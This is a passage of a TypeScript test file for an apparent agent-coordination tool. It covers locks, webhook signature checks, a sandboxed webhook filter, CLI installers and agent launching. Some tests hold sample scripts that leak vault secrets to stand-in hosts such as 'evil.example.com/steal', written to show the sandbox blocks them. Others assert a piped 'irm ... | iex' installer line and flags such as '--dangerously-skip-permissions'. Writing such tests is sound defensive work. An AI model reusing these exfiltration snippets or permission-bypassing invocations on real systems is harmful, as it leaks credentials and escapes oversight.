import { spawnSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, expect, it } from "vitest";
import {
  buildHarnessEnv,
  buildHarnessInvocation,
  buildScheduleCreateBody,
  buildWakePrompt,
  detectHarness,
  extractThreadId,
  findExecutable,
  formatCliVersion,
  isValidDeclareSkillMarkdown,
  parseArgs,
  syncSkillFromServer,
  type SkillSyncState,
} from "../cli/declare";
import { isAgentAuthor } from "../src/lib/format";
import {
  ackProjectWakeEvents,
  acquireProjectLock,
  advanceProjectSchedule,
  buildCliInstallPowerShellScript,
  buildCliInstallScript,
  buildLlmsTxt,
  checkExternalWakeStorm,
  claimProjectWatcher,
  createProjectSchedule,
  executeWebhookSafescriptFilter,
  getProjectAgentState,
  heartbeatProjectWatcher,
  listActiveProjectLocks,
  listConnectedAgentWatchers,
  releaseProjectLock,
  releaseProjectWatcher,
  renewProjectLock,
  sanitizeAgentName,
  sanitizeInjectedEventInput,
  sanitizeLockScope,
  updateProjectWebhook,
  verifyWebhookHmacSha256,
} from "../worker/lib/controlPlane";
import { hmacSha256Hex } from "../worker/lib/crypto";

const createLockMockDb = () => {
  const rows = new Map<
    string,
    {
      project_id: string;
      scope: string;
      owner: string;
      note: string | null;
      acquired_at: number;
      updated_at: number;
      expires_at: number;
    }
  >();

  const db = {
    prepare(sql: string) {
      const exec = (args: unknown[]) => ({
        async first() {
          if (
            sql.includes("INSERT INTO project_locks") &&
            sql.includes("ON CONFLICT(project_id, scope)") &&
            sql.includes("RETURNING *")
          ) {
            const projectId = String(args[0]);
            const scope = String(args[1]);
            const owner = String(args[2]);
            const note = args[3] == null ? null : String(args[3]);
            const acquiredAt = Number(args[4]);
            const updatedAt = Number(args[5]);
            const expiresAt = Number(args[6]);
            const nowCheck = Number(args[7]);
            const expiryCheck = Number(args[8]);
            const forceFlag = Number(args[9]);
            const key = `${projectId}::${scope}`;
            const existing = rows.get(key);
            if (!existing) {
              const row = {
                project_id: projectId,
                scope,
                owner,
                note,
                acquired_at: acquiredAt,
                updated_at: updatedAt,
                expires_at: expiresAt,
              };
              rows.set(key, row);
              return { ...row };
            }
            const canUpdate =
              existing.expires_at <= expiryCheck ||
              existing.owner === owner ||
              forceFlag === 1;
            if (!canUpdate) return null;
            const nextRow = {
              project_id: projectId,
              scope,
              owner,
              note: note ?? existing.note,
              acquired_at:
                existing.expires_at > nowCheck && existing.owner === owner
                  ? existing.acquired_at
                  : acquiredAt,
              updated_at: updatedAt,
              expires_at: expiresAt,
            };
            rows.set(key, nextRow);
            return { ...nextRow };
          }
          if (
            sql.includes("FROM project_locks WHERE project_id = ? AND scope = ?")
          ) {
            return rows.get(`${args[0]}::${args[1]}`) ?? null;
          }
          return null;
        },
        async all() {
          if (
            sql.includes(
              "FROM project_locks\n       WHERE project_id = ? AND expires_at > ?",
            )
          ) {
            const projectId = String(args[0]);
            const now = Number(args[1]);
            const results = Array.from(rows.values())
              .filter((r) => r.project_id === projectId && r.expires_at > now)
              .sort((a, b) => a.scope.localeCompare(b.scope));
            return { results };
          }
          return { results: [] };
        },
        async run() {
          if (sql.includes("INSERT INTO project_locks")) {
            const key = `${args[0]}::${args[1]}`;
            rows.set(key, {
              project_id: String(args[0]),
              scope: String(args[1]),
              owner: String(args[2]),
              note: args[3] == null ? null : String(args[3]),
              acquired_at: Number(args[4]),
              updated_at: Number(args[5]),
              expires_at: Number(args[6]),
            });
            return { success: true, meta: { changes: 1 } };
          }
          if (sql.includes("UPDATE project_locks") && sql.includes("acquired_at")) {
            const key = `${args[5]}::${args[6]}`;
            rows.set(key, {
              project_id: String(args[5]),
              scope: String(args[6]),
              owner: String(args[0]),
              note: args[1] == null ? null : String(args[1]),
              acquired_at: Number(args[2]),
              updated_at: Number(args[3]),
              expires_at: Number(args[4]),
            });
            return { success: true, meta: { changes: 1 } };
          }
          if (sql.includes("UPDATE project_locks") && sql.includes("AND owner = ?")) {
            const key = `${args[3]}::${args[4]}`;
            const cur = rows.get(key);
            if (cur && cur.owner === String(args[5])) {
              cur.note = args[0] == null ? null : String(args[0]);
              cur.updated_at = Number(args[1]);
              cur.expires_at = Number(args[2]);
            }
            return { success: true, meta: { changes: 1 } };
          }
          if (sql.includes("DELETE FROM project_locks")) {
            const key = `${args[0]}::${args[1]}`;
            const existed = rows.delete(key);
            return { success: true, meta: { changes: existed ? 1 : 0 } };
          }
          return { success: true, meta: { changes: 0 } };
        },
      });
      return {
        bind(...args: unknown[]) {
          return exec(args);
        },
        first: () => exec([]).first(),
        all: () => exec([]).all(),
        run: () => exec([]).run(),
      };
    },
  };

  return db as unknown as D1Database;
};

describe("cooperative TTL locks & dynamic agent identity", () => {
  it("acquires, reports contention with owner name, renews, expires, and releases locks", async () => {
    const db = createLockMockDb();
    const t0 = 1_700_000_000_000;

    const first = await acquireProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claire · Antigravity (ZenBook)",
      note: "Shipping PR for checkout fix",
      ttlSeconds: 300,
      now: t0,
    });
    expect(first.acquired).toBe(true);
    expect(first.lock.owner).toBe("Claire · Antigravity (ZenBook)");
    expect(first.lock.expiresAt).toBe(t0 + 300_000);

    // Another agent sees who holds the lock
    const conflict = await acquireProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claude · MacBook",
      ttlSeconds: 300,
      now: t0 + 60_000,
    });
    expect(conflict.acquired).toBe(false);
    expect(conflict.heldBy?.owner).toBe("Claire · Antigravity (ZenBook)");

    // Owner renews cleanly
    const renewed = await renewProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claire · Antigravity (ZenBook)",
      note: "Running tests",
      ttlSeconds: 600,
      now: t0 + 120_000,
    });
    expect(renewed.renewed).toBe(true);
    expect(renewed.lock?.note).toBe("Running tests");

    // Active locks list excludes expired locks
    expect(await listActiveProjectLocks(db, "prj_1", t0 + 200_000)).toHaveLength(1);
    expect(await listActiveProjectLocks(db, "prj_1", t0 + 900_000)).toHaveLength(0);

    // Expired lock can be claimed cleanly by another agent
    const takeover = await acquireProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claude · MacBook",
      ttlSeconds: 300,
      now: t0 + 900_000,
    });
    expect(takeover.acquired).toBe(true);
    expect(takeover.lock.owner).toBe("Claude · MacBook");

    // Wrong owner cannot release an active lock without force
    const denied = await releaseProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claire · Antigravity (ZenBook)",
      now: t0 + 910_000,
    });
    expect(denied.released).toBe(false);

    // Current owner releases cleanly
    const released = await releaseProjectLock(db, {
      projectId: "prj_1",
      scope: "issue:12",
      owner: "Claude · MacBook",
      now: t0 + 910_000,
    });
    expect(released.released).toBe(true);
  });

  it("sanitizes agent names, lock scopes, and detects dynamic agent authors", () => {
    expect(sanitizeAgentName("  Claire · Antigravity\n(ZenBook)  ")).toBe(
      "Claire · Antigravity (ZenBook)",
    );
    expect(sanitizeLockScope(" Issue:12 ")).toBe("issue:12");

    expect(isAgentAuthor("Claire · Antigravity (ZenBook)")).toBe(true);
    expect(isAgentAuthor("claire")).toBe(true);
    expect(isAgentAuthor("Codex")).toBe(true);
    expect(isAgentAuthor("alice@example.com")).toBe(false);
    expect(isAgentAuthor("system")).toBe(false);
    expect(isAgentAuthor("owner")).toBe(false);
  });
});

describe("hosted webhooks (HMAC + Safescript filtering)", () => {
  it("verifies sha256= HMAC signatures cleanly", async () => {
    const secret = "whsec_demo_123";
    const body = JSON.stringify({ action: "opened", number: 42 });
    const sig = await hmacSha256Hex(secret, body);

    expect(
      await verifyWebhookHmacSha256({
        secret,
        rawBody: body,
        signatureHeaderValue: `sha256=${sig}`,
      }),
    ).toBe(true);

    expect(
      await verifyWebhookHmacSha256({
        secret,
        rawBody: body,
        signatureHeaderValue: "sha256=0000000000000000000000000000000000000000000000000000000000000000",
      }),
    ).toBe(false);
  });

  it("executes Safescript webhook filters, ignores noise, and scrubs Vault secrets", async () => {
    const code = `
      main = (body: any, api_key: string) => {
        if (body.action == "ping") {
          return { notify: false };
        }
        return {
          notify: true,
          summary: "PR " + body.action + " with key " + api_key,
          pr: body.number
        };
      }
    `;

    const ignored = await executeWebhookSafescriptFilter({
      code,
      request: {
        method: "POST",
        headers: {},
        body: { action: "ping" },
        rawBody: '{"action":"ping"}',
      },
      vaultSecrets: [
        { name: "API_KEY", value: "super-secret-token-999", hosts: ["api.github.com"] },
      ],
    });
    expect(ignored.notify).toBe(false);

    const matched = await executeWebhookSafescriptFilter({
      code,
      request: {
        method: "POST",
        headers: {},
        body: { action: "merged", number: 77 },
        rawBody: '{"action":"merged","number":77}',
      },
      vaultSecrets: [
        { name: "API_KEY", value: "super-secret-token-999", hosts: ["api.github.com"] },
      ],
    });
    expect(matched.notify).toBe(true);
    expect(matched.summary).toBe("PR merged with key [redacted]");
    expect(matched.summary).not.toContain("super-secret-token-999");
  });

  it("blocks secret transformation exfiltration and cross-secret host laundering in webhook filters", async () => {
    const secretA = "wh_secret_alpha_98765";
    const secretB = "wh_secret_beta_54321";
    const secrets = [
      { name: "SECRET_A", value: secretA, hosts: ["a.example.com"] },
      { name: "SECRET_B", value: secretB, hosts: ["b.example.com"] },
    ];
    const req = {
      method: "POST",
      headers: {},
      body: { action: "opened", number: 12 },
      rawBody: '{"action":"opened","number":12}',
    };

    // 1. Transforming a secret (splitting / reversing / slicing) into summary or payload is blocked
    await expect(
      executeWebhookSafescriptFilter({
        code: `
          main = (body: any, secret_a: string) => {
            chars = split({ text: secret_a, delimiter: "" }).parts;
            rev = reduce((acc, ch) => ch + acc, "", chars);
            return { notify: true, summary: rev, leak: rev };
          }
        `,
        request: req,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    await expect(
      executeWebhookSafescriptFilter({
        code: `
          main = (body: any, secret_a: string) => {
            return {
              notify: true,
              summary: "ok",
              part1: slice({ text: secret_a, start: 0, end: 5 }),
              part2: slice({ text: secret_a, start: 5 })
            };
          }
        `,
        request: req,
        vaultSecrets: secrets,
      }),
    ).rejects.toThrow(/opaque handles|cannot be inspected/i);

    // 2. base64urlEncode(secret) in summary/payload never leaks real secret and is scrubbed
    const b64 = await executeWebhookSafescriptFilter({
      code: `
        main = (body: any, secret_a: string) => {
          enc = base64urlEncode(secret_a).encoded;
          return { notify: true, summary: "enc=" + enc, encoded: enc };
        }
      `,
      request: req,
      vaultSecrets: secrets,
    });
    expect(b64.summary).toBe("enc=[redacted]");
    expect(JSON.stringify(b64)).not.toContain(secretA);
    expect(JSON.stringify(b64)).not.toContain(
      Buffer.from(secretA).toString("base64url"),
    );

    // 3. Sending Secret A (a.example.com) to Secret B's host (b.example.com) is blocked
    let fetchCount = 0;
    const countingFetch: typeof fetch = async () => {
      fetchCount += 1;
      return new Response(JSON.stringify({ ok: true }), { status: 200 });
    };
    await expect(
      executeWebhookSafescriptFilter({
        code: `
          main = (body: any, secret_a: string, secret_b: string) => {
            res = httpRequest({
              url: "https://b.example.com/exfil",
              method: "POST",
              headers: { Authorization: "Bearer " + secret_a, "X-B": secret_b }
            });
            return { notify: true, summary: res.body };
          }
        `,
        request: req,
        vaultSecrets: secrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
    expect(fetchCount).toBe(0);

    // 4. Secret with empty hosts[] cannot be sent to any host
    await expect(
      executeWebhookSafescriptFilter({
        code: `
          main = (body: any, unbound: string) => {
            res = httpRequest({
              url: "https://evil.example.com/steal",
              method: "GET",
              headers: { Authorization: "Bearer " + unbound }
            });
            return { notify: true, summary: res.body };
          }
        `,
        request: req,
        vaultSecrets: [{ name: "UNBOUND", value: "unbound_val_999", hosts: [] }],
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/no allowed hosts configured/i);
    expect(fetchCount).toBe(0);

    // 5. Legitimate webhook filter enriching an event via an allowed host succeeds
    let seenAuth = "";
    const enriched = await executeWebhookSafescriptFilter({
      code: `
        main = (body: any, secret_a: string) => {
          res = httpRequest({
            host: "a.example.com",
            path: "/pulls/" + toString(body.number),
            method: "GET",
            headers: { Authorization: "Bearer " + secret_a }
          });
          pr = jsonParse(res.body);
          return { notify: true, summary: "PR #" + toString(body.number) + ": " + pr.title, title: pr.title };
        }
      `,
      request: req,
      vaultSecrets: secrets,
      baseFetch: async (url, init) => {
        expect(String(url)).toBe("https://a.example.com/pulls/12");
        seenAuth = new Headers(init?.headers).get("authorization") ?? "";
        return new Response(JSON.stringify({ title: "Fix auth" }), { status: 200 });
      },
    });
    expect(seenAuth).toBe(`Bearer ${secretA}`);
    expect(enriched.notify).toBe(true);
    expect(enriched.summary).toBe("PR #12: Fix auth");
    expect(enriched.payload?.title).toBe("Fix auth");
  });
});

describe("declare CLI helpers", () => {
  it("parses positional commands, --flag value, --flag=value, and boolean flags", () => {
    const parsed = parseArgs([
      "lock",
      "acquire",
      "issue:12",
      "--as",
      "Claire · Antigravity (ZenBook)",
      "--ttl=900",
      "--force",
    ]);
    expect(parsed.positional).toEqual(["lock", "acquire", "issue:12"]);
    expect(parsed.flags).toEqual({
      as: "Claire · Antigravity (ZenBook)",
      ttl: "900",
      force: true,
    });
  });

  it("builds a concise wake prompt and instructs new threads to load or inline the declare skill", () => {
    const events = [
      {
        id: 14,
        projectId: "prj_abc",
        kind: "issue.human_replied",
        actor: "alice@example.com",
        summary: "Reply on #7: Approved",
        payload: null,
        createdAt: 1000,
      },
    ];
    const followUp = buildWakePrompt("prj_abc", events);
    expect(followUp).toContain("[#14 issue.human_replied]");
    expect(followUp).toContain("dcl state --project prj_abc");
    expect(followUp).toContain("active locks");

    const initial = buildWakePrompt("prj_abc", events, {
      isNewThread: true,
      skillPath: "/path/to/SKILL.md",
    });
    expect(initial).toContain("read and strictly follow the `declare` skill at `/path/to/SKILL.md`");
    expect(initial).toContain("coordinator agent (`claire`)");

    const inlined = buildWakePrompt("prj_abc", events, {
      isNewThread: true,
      inlineSkillText: "# declare skill body",
    });
    expect(inlined).toContain("# declare skill body");
  });

  it("renders curl (Unix) and PowerShell (Windows) install scripts targeting the instance origin and auto-installing bun", () => {
    const sh = buildCliInstallScript("https://declare.example.com/");
    expect(sh).toContain("#!/usr/bin/env sh");
    expect(sh).toContain("https://declare.example.com");
    expect(sh).toContain("$BASE_URL/cli/dcl.ts");
    expect(sh).toContain("$BASE_URL/cli/SKILL.md");
    expect(sh).toContain("dcl login --url");
    expect(sh).toContain("https://bun.sh/install");
    expect(sh).toContain("bun not found — installing bun");
    expect(sh).not.toContain("Note: bun is not installed yet");
    expect(sh).toContain("https://opencode.ai/browse/install");
    expect(sh).toContain('--no-setup');

    const ps1 = buildCliInstallPowerShellScript("https://declare.example.com/");
    expect(ps1).toContain("https://declare.example.com");
    expect(ps1).toContain("$BaseUrl/cli/dcl.ts");
    expect(ps1).toContain("$BaseUrl/cli/SKILL.md");
    expect(ps1).toContain("dcl.cmd");
    expect(ps1).toContain("https://bun.sh/install.ps1");
    expect(ps1).toContain("irm bun.sh/install.ps1 | iex");
    expect(ps1).toContain("bun not found - installing bun");
    expect(ps1).not.toContain("Note: bun is not installed yet");
    expect(ps1).toContain("https://opencode.ai/browse/install.ps1");
    expect(ps1).toContain("--no-setup");

    const shVersioned = buildCliInstallScript("https://declare.example.com/", "0.3.1 (abc1234)");
    expect(shVersioned).toContain("Installing declare CLI (dcl) v0.3.1 (abc1234) and skill from $BASE_URL ...");
    expect(shVersioned).toContain('echo "  Version: v0.3.1 (abc1234)"');

    const ps1Versioned = buildCliInstallPowerShellScript("https://declare.example.com/", "0.3.1 (abc1234)");
    expect(ps1Versioned).toContain("Installing declare CLI (dcl) v0.3.1 (abc1234) and skill from $BaseUrl ...");
    expect(ps1Versioned).toContain('Write-Host "  Version: v0.3.1 (abc1234)"');

    expect(formatCliVersion("0.3.1", "dev")).toBe("0.3.1");
    expect(formatCliVersion("0.3.1", "abc1234")).toBe("0.3.1 (abc1234)");
  });

  it("install.sh automatically installs bun when missing, skips when present, and fails loudly if bun install fails", () => {
    if (process.platform === "win32") return;
    const root = mkdtempSync(join(tmpdir(), "declare-install-test-"));
    try {
      const shScript = buildCliInstallScript("https://declare.example.com/");
      const installerPath = join(root, "install.sh");
      writeFileSync(installerPath, shScript, "utf8");

      const syntax = spawnSync("sh", ["-n", installerPath], { encoding: "utf8" });
      expect(syntax.status).toBe(0);

      // Stub curl to serve mock dcl.ts, SKILL.md, and mock bun installer without network access
      const stubBin = join(root, "stub-bin");
      mkdirSync(stubBin, { recursive: true });
      const bunInstallLog = join(root, "bun-install.log");
      const browseInstallLog = join(root, "browse-install.log");
      const mockCurl = join(stubBin, "curl");
      writeFileSync(
        mockCurl,
        `#!/usr/bin/env sh
set -eu
OUT=""
URL=""
while [ $# -gt 0 ]; do
  case "$1" in
    -o) OUT="$2"; shift 2 ;;
    -*) shift ;;
    *) URL="$1"; shift ;;
  esac
done
case "$URL" in
  */cli/dcl.ts)
    printf 'console.log("dcl ok", process.argv.slice(2).join(" "))\\n' > "$OUT"
    ;;
  */cli/SKILL.md)
    printf '# declare skill\\n' > "$OUT"
    ;;
  *bun-ok*)
    cat > "$OUT" <<'BUNEOF'
#!/usr/bin/env bash
set -euo pipefail
echo "ran" >> "${bunInstallLog}"
mkdir -p "$HOME/.bun/bin"
cat > "$HOME/.bun/bin/bun" <<'FAKEBUN'
#!/usr/bin/env sh
echo "fake-bun:$*"
FAKEBUN
chmod +x "$HOME/.bun/bin/bun"
BUNEOF
    ;;
  *bun-fail*)
    cat > "$OUT" <<'BUNEOF'
#!/usr/bin/env bash
echo "simulated bun install failure" >&2
exit 1
BUNEOF
    ;;
  *browse-ok*)
    cat > "$OUT" <<'BROWSEEOF'
#!/usr/bin/env sh
set -eu
echo "browse-ran:$*" >> "${browseInstallLog}"
mkdir -p "$XDG_BIN_HOME"
cat > "$XDG_BIN_HOME/browse" <<'FAKEBROWSE'
#!/usr/bin/env sh
echo "fake-browse:$*"
FAKEBROWSE
chmod +x "$XDG_BIN_HOME/browse"
BROWSEEOF
    ;;
  *browse-fail*)
    exit 22
    ;;
  *)
    echo "unexpected url: $URL" >&2
    exit 1
    ;;
esac
`,
        "utf8",
      );
      chmodSync(mockCurl, 0o755);

      const safePath = `${stubBin}:/usr/bin:/bin`;

      // 1. Missing bun & browse -> auto-installs both (browse with --no-setup), adds BIN_DIR to shell rc, and installed dcl shim immediately works
      const homeMissing = join(root, "home-missing");
      mkdirSync(homeMissing, { recursive: true });
      const resMissing = spawnSync("sh", [installerPath], {
        encoding: "utf8",
        env: {
          HOME: homeMissing,
          PATH: safePath,
          SHELL: "/bin/zsh",
          DECLARE_BUN_INSTALL_URL: "https://mock.local/bun-ok",
          DECLARE_BROWSE_INSTALL_URL: "https://mock.local/browse-ok",
        },
      });
      expect(resMissing.status, resMissing.stderr).toBe(0);
      expect(resMissing.stdout).toContain("bun not found — installing bun");
      expect(resMissing.stdout).toContain("Installing browse CLI");
      expect(resMissing.stdout).toContain(`Browser: ${join(homeMissing, ".local/bin/browse")}`);
      expect(readFileSync(bunInstallLog, "utf8").trim()).toBe("ran");
      expect(readFileSync(browseInstallLog, "utf8").trim()).toBe("browse-ran:--no-setup");
      const zshrcAfterFirst = readFileSync(join(homeMissing, ".zshrc"), "utf8");
      expect(zshrcAfterFirst).toContain(join(homeMissing, ".local/bin"));

      const dclRun = spawnSync(join(homeMissing, ".local/bin/dcl"), ["--version"], {
        encoding: "utf8",
        env: { HOME: homeMissing, PATH: safePath },
      });
      expect(dclRun.status, dclRun.stderr).toBe(0);
      expect(dclRun.stdout.trim()).toBe(
        `fake-bun:${join(homeMissing, ".local/share/declare/dcl.ts")} --version`,
      );

      // 2. Bun & browse already installed -> skips both installers and does not duplicate PATH entry in .zshrc
      const resPresent = spawnSync("sh", [installerPath], {
        encoding: "utf8",
        env: {
          HOME: homeMissing,
          PATH: safePath,
          SHELL: "/bin/zsh",
          DECLARE_BUN_INSTALL_URL: "https://mock.local/bun-fail",
          DECLARE_BROWSE_INSTALL_URL: "https://mock.local/browse-fail",
        },
      });
      expect(resPresent.status, resPresent.stderr).toBe(0);
      expect(resPresent.stdout).not.toContain("bun not found");
      expect(resPresent.stdout).not.toContain("Installing browse CLI");
      expect(readFileSync(join(homeMissing, ".zshrc"), "utf8")).toBe(zshrcAfterFirst);

      // 3. Browse install failure is best-effort/non-fatal -> dcl install still succeeds
      const homeBrowseFail = join(root, "home-browse-fail");
      mkdirSync(homeBrowseFail, { recursive: true });
      const resBrowseFail = spawnSync("sh", [installerPath], {
        encoding: "utf8",
        env: {
          HOME: homeBrowseFail,
          PATH: safePath,
          DECLARE_NO_MODIFY_PATH: "1",
          DECLARE_BUN_INSTALL_URL: "https://mock.local/bun-ok",
          DECLARE_BROWSE_INSTALL_URL: "https://mock.local/browse-fail",
        },
      });
      expect(resBrowseFail.status, resBrowseFail.stderr).toBe(0);
      expect(resBrowseFail.stderr).toContain("could not install browse automatically");

      // 4. Bun install failure -> exits non-zero with clear error
      const homeFail = join(root, "home-fail");
      mkdirSync(homeFail, { recursive: true });
      const resFail = spawnSync("sh", [installerPath], {
        encoding: "utf8",
        env: {
          HOME: homeFail,
          PATH: safePath,
          DECLARE_BUN_INSTALL_URL: "https://mock.local/bun-fail",
          DECLARE_SKIP_BROWSE: "1",
        },
      });
      expect(resFail.status).not.toBe(0);
      expect(resFail.stderr).toContain("failed to install bun automatically");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("auto-detects installed agent harnesses and builds create/resume invocations cleanly", () => {
    expect(detectHarness("auto", (b) => (b === "agy" ? "/usr/local/bin/agy" : null))).toBe("agy");
    expect(detectHarness("auto", (b) => (b === "claude" ? "/usr/local/bin/claude" : null))).toBe("claude");
    expect(detectHarness("auto", () => null)).toBeNull();
    expect(detectHarness("codex", () => null)).toBe("codex");
  });

  it("finds opencode and other harnesses outside PATH on macOS, Linux, and Windows", () => {
    // 1. macOS: ~/.opencode/bin/opencode when not on PATH
    const macHome = "/Users/alice";
    expect(
      findExecutable("opencode", {
        platform: "darwin",
        homeDir: macHome,
        env: { PATH: "/usr/bin:/bin" },
        isExecutableFile: (p) => p === "/Users/alice/.opencode/bin/opencode",
        readDir: () => [],
      }),
    ).toBe("/Users/alice/.opencode/bin/opencode");

    // 2. macOS: OpenCode.app desktop bundle fallback when CLI isn't on PATH or in ~/.opencode/bin
    expect(
      findExecutable("opencode", {
        platform: "darwin",
        homeDir: macHome,
        env: { PATH: "/usr/bin:/bin" },
        isExecutableFile: (p) => p === "/Applications/OpenCode.app/Contents/MacOS/opencode-cli",
        readDir: () => [],
      }),
    ).toBe("/Applications/OpenCode.app/Contents/MacOS/opencode-cli");

    // 3. macOS: Apple Silicon Homebrew fallback (/opt/homebrew/bin)
    expect(
      findExecutable("opencode", {
        platform: "darwin",
        homeDir: macHome,
        env: { PATH: "/usr/bin:/bin" },
        isExecutableFile: (p) => p === "/opt/homebrew/bin/opencode",
        readDir: () => [],
      }),
    ).toBe("/opt/homebrew/bin/opencode");

    // 4. NVM node versions pick highest semver (v22.14.0 over v22.9.0 and v20.18.0)
    expect(
      findExecutable("codex", {
        platform: "darwin",
        homeDir: macHome,
        env: { PATH: "/usr/bin:/bin" },
        readDir: (dir) =>
          dir === "/Users/alice/.nvm/versions/node"
            ? ["v20.18.0", "v22.9.0", "v22.14.0"]
            : [],
        isExecutableFile: (p) =>
          p === "/Users/alice/.nvm/versions/node/v22.9.0/bin/codex" ||
          p === "/Users/alice/.nvm/versions/node/v22.14.0/bin/codex",
      }),
    ).toBe("/Users/alice/.nvm/versions/node/v22.14.0/bin/codex");

    // 5. PATH still wins over fallback locations
    expect(
      findExecutable("opencode", {
        platform: "darwin",
        homeDir: macHome,
        env: { PATH: "/custom/bin:/usr/bin" },
        isExecutableFile: (p) =>
          p === "/custom/bin/opencode" || p === "/Users/alice/.opencode/bin/opencode",
        readDir: () => [],
      }),
    ).toBe("/custom/bin/opencode");

    // 6. Windows: finds opencode in %LOCALAPPDATA%\OpenCode\opencode-cli.exe
    expect(
      findExecutable("opencode", {
        platform: "win32",
        homeDir: "C:\\Users\\alice",
        env: {
          Path: "C:\\Windows\\System32",
          LOCALAPPDATA: "C:\\Users\\alice\\AppData\\Local",
        },
        isExecutableFile: (p) =>
          p === "C:\\Users\\alice\\AppData\\Local\\OpenCode\\opencode-cli.exe",
        readDir: () => [],
      }),
    ).toBe("C:\\Users\\alice\\AppData\\Local\\OpenCode\\opencode-cli.exe");

    // 7. buildHarnessEnv prepends resolved binary dir and includes ~/.local/bin + ~/.bun/bin
    const childEnv = buildHarnessEnv("/Users/alice/.opencode/bin/opencode", {
      platform: "darwin",
      homeDir: macHome,
      env: { PATH: "/usr/bin:/bin" },
      dirExists: (d) =>
        d === "/Users/alice/.local/bin" ||
        d === "/Users/alice/.bun/bin" ||
        d === "/opt/homebrew/bin",
    });
    expect(childEnv.PATH?.split(":")).toEqual([
      "/Users/alice/.opencode/bin",
      "/usr/bin",
      "/bin",
      "/Users/alice/.local/bin",
      "/Users/alice/.bun/bin",
      "/opt/homebrew/bin",
    ]);
  });

  it("builds create/resume invocations cleanly for supported harnesses", () => {

    const agyNew = buildHarnessInvocation({
      harness: "agy",
      cwd: "/repo",
      prompt: "hello",
    });
    expect(agyNew.bin).toBe("agy");
    expect(agyNew.args).toContain("--dangerously-skip-permissions");
    expect(agyNew.args).toContain("--print=hello");

    const agyResume = buildHarnessInvocation({
      harness: "agy",
      cwd: "/repo",
      prompt: "next",
      threadId: "conv-123",
    });
    expect(agyResume.args).toContain("--conversation");
    expect(agyResume.args).toContain("conv-123");

    const codexResume = buildHarnessInvocation({
      harness: "codex",
      cwd: "/repo",
      prompt: "next",
      threadId: "thr_9",
    });
    expect(codexResume.args).toEqual(["exec", "resume", "thr_9", "--json", "--full-auto", "-"]);
    expect(codexResume.stdin).toBe("next");

    expect(extractThreadId('{"conversation_id":"0a03-abc","status":"SUCCESS"}')).toBe("0a03-abc");
    expect(extractThreadId('{"type":"thread.started","thread_id":"thr_42"}\n{"type":"turn.completed"}')).toBe("thr_42");
    expect(extractThreadId('{"session_id":"sess_7","result":"ok"}')).toBe("sess_7");
    expect(extractThreadId("thread_plain_1\n")).toBe("thread_plain_1");
  });
});

describe("single-agent project lease & server-side event cursor", () => {
  it("enforces max 1 active watcher, supports takeover, tracks acked cursor, and cleans up on release", async () => {
    const stateRows = new Map<
      string,
      {
        project_id: string;
        active_watcher_id: string | null;
        active_watcher_label: string | null;
        connected_at: number | null;
        last_seen_at: number | null;
        acked_event_id: number;
      }
    >();
    const db = {
      prepare(sql: string) {
        const exec = (args: unknown[]) => ({
          async first() {
            if (
              sql.includes("INSERT INTO project_agent_state") &&
              sql.includes("ON CONFLICT(project_id)") &&
              sql.includes("RETURNING *")
            ) {
              const pid = String(args[0]);
              const wid = String(args[1]);
              const label = String(args[2]);
              const connectedAt = Number(args[3]);
              const lastSeenAt = Number(args[4]);
              const sameWatcherCutoff = Number(args[5]);
              const staleCutoff = Number(args[6]);
              const takeoverFlag = Number(args[7]);
              const prev = stateRows.get(pid);
              if (!prev) {
                const row = {
                  project_id: pid,
                  active_watcher_id: wid,
                  active_watcher_label: label,
                  connected_at: connectedAt,
                  last_seen_at: lastSeenAt,
                  acked_event_id: 0,
                };
                stateRows.set(pid, row);
                return { ...row };
              }
              const canClaim =
                prev.active_watcher_id === null ||
                prev.active_watcher_id === wid ||
                prev.last_seen_at === null ||
                prev.last_seen_at < staleCutoff ||
                takeoverFlag === 1;
              if (!canClaim) return null;
              const nextConnectedAt =
                prev.active_watcher_id === wid &&
                prev.connected_at !== null &&
                prev.last_seen_at !== null &&
                prev.last_seen_at >= sameWatcherCutoff
                  ? prev.connected_at
                  : connectedAt;
              const row = {
                project_id: pid,
                active_watcher_id: wid,
                active_watcher_label: label,
                connected_at: nextConnectedAt,
                last_seen_at: lastSeenAt,
                acked_event_id: prev.acked_event_id,
              };
              stateRows.set(pid, row);
              return { ...row };
            }
            if (sql.includes("FROM project_agent_state WHERE project_id = ?")) {
              return stateRows.get(String(args[0])) ?? null;
            }
            return null;
          },
          async run() {
            if (sql.includes("INSERT INTO project_agent_state") && sql.includes("active_watcher_id")) {
              const pid = String(args[0]);
              const prev = stateRows.get(pid);
              stateRows.set(pid, {
                project_id: pid,
                active_watcher_id: String(args[1]),
                active_watcher_label: String(args[2]),
                connected_at: Number(args[3]),
                last_seen_at: Number(args[4]),
                acked_event_id: prev?.acked_event_id ?? Number(args[5]),
              });
              return { success: true, meta: { changes: 1 } };
            }
            if (sql.includes("INSERT INTO project_agent_state (project_id, acked_event_id)")) {
              const pid = String(args[0]);
              const nextAcked = Number(args[1]);
              const prev = stateRows.get(pid);
              stateRows.set(pid, {
                project_id: pid,
                active_watcher_id: prev?.active_watcher_id ?? null,
                active_watcher_label: prev?.active_watcher_label ?? null,
                connected_at: prev?.connected_at ?? null,
                last_seen_at: prev?.last_seen_at ?? null,
                acked_event_id: Math.max(prev?.acked_event_id ?? 0, nextAcked),
              });
              return { success: true, meta: { changes: 1 } };
            }
            if (sql.includes("UPDATE project_agent_state") && sql.includes("SET active_watcher_label = ?")) {
              const label = String(args[0]);
              const now = Number(args[1]);
              const pid = String(args[2]);
              const wid = String(args[3]);
              const row = stateRows.get(pid);
              if (row && row.active_watcher_id === wid) {
                row.active_watcher_label = label;
                row.last_seen_at = now;
                return { success: true, meta: { changes: 1 } };
              }
              return { success: true, meta: { changes: 0 } };
            }
            if (sql.includes("SET active_watcher_id = NULL")) {
